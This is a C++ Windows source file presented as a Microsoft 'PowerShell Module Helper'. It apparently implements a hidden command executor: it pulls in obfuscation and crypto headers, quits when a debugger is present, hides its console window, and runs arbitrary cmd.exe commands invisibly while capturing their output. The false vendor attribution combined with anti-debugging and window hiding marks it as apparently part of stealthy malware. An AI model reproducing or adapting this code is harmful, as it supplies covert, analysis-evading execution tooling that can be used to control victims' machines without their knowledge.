// Windows PowerShell Module Helper
// (c) Microsoft Corporation

#define WIN32_LEAN_AND_MEAN
#define _WIN32_WINNT 0x0601

#include <windows.h>
#include <string>
#include <vector>
#include <iostream>
#include <sstream>

#include "crypto.hpp"
#include "obf.hpp"

std::string oem_to_utf8(const std::string& str) {
    if (str.empty()) return "";
    int size = MultiByteToWideChar(CP_OEMCP, 0, str.c_str(), -1, nullptr, 0);
    if (size <= 0) return "";
    std::wstring wstr(size - 1, 0);
    MultiByteToWideChar(CP_OEMCP, 0, str.c_str(), -1, &wstr[0], size);
    int utf8_size = WideCharToMultiByte(CP_UTF8, 0, wstr.c_str(), -1, nullptr, 0, nullptr, nullptr);
    if (utf8_size <= 0) return "";
    std::string result(utf8_size - 1, 0);
    WideCharToMultiByte(CP_UTF8, 0, wstr.c_str(), -1, &result[0], utf8_size, nullptr, nullptr);
    return result;
}

std::string exec_command(const std::string& cmd) {
    std::string result;
    SECURITY_ATTRIBUTES sa = {sizeof(SECURITY_ATTRIBUTES), nullptr, TRUE};
    HANDLE hRead, hWrite;
    if (!CreatePipe(&hRead, &hWrite, &sa, 0)) return "Error: CreatePipe failed";
    
    SetHandleInformation(hRead, HANDLE_FLAG_INHERIT, 0);
    
    STARTUPINFOA si = {sizeof(STARTUPINFOA)};
    si.dwFlags = STARTF_USESHOWWINDOW | STARTF_USESTDHANDLES;
    si.wShowWindow = SW_HIDE;
    si.hStdOutput = hWrite;
    si.hStdError = hWrite;
    
    PROCESS_INFORMATION pi;
    std::string cmdLineStr = "cmd.exe /c " + cmd;
    std::vector<char> cmdLine(cmdLineStr.begin(), cmdLineStr.end());
    cmdLine.push_back(0);
    
    if (CreateProcessA(nullptr, cmdLine.data(), nullptr, nullptr, TRUE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        CloseHandle(hWrite);
        char buffer[4096] = {0};
        DWORD bytesRead;
        while (ReadFile(hRead, buffer, sizeof(buffer) - 1, &bytesRead, nullptr) && bytesRead > 0) {
            buffer[bytesRead] = 0;
            result += buffer;
        }
        WaitForSingleObject(pi.hProcess, 30000);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    } else {
        CloseHandle(hWrite);
        result = "Error: CreateProcess failed";
    }
    CloseHandle(hRead);
    return oem_to_utf8(result);
}

int main(int argc, char* argv[]) {
    // Anti-debug check
    if (Obf::IsDbg()) return 0;
    
    HWND console = GetConsoleWindow();
    if (console) ShowWindow(console, SW_HIDE);
    
    if (argc < 2) {
        std::cout << "Usage: executor <command>" << std::endl;
        return 1;
    }
    
    std::string cmd;
    for (int i = 1; i < argc; i++) {
        if (i > 1) cmd += " ";
        cmd += argv[i];
    }
    
    std::string output = exec_command(cmd);
    std::cout << output;
    
    return 0;
}
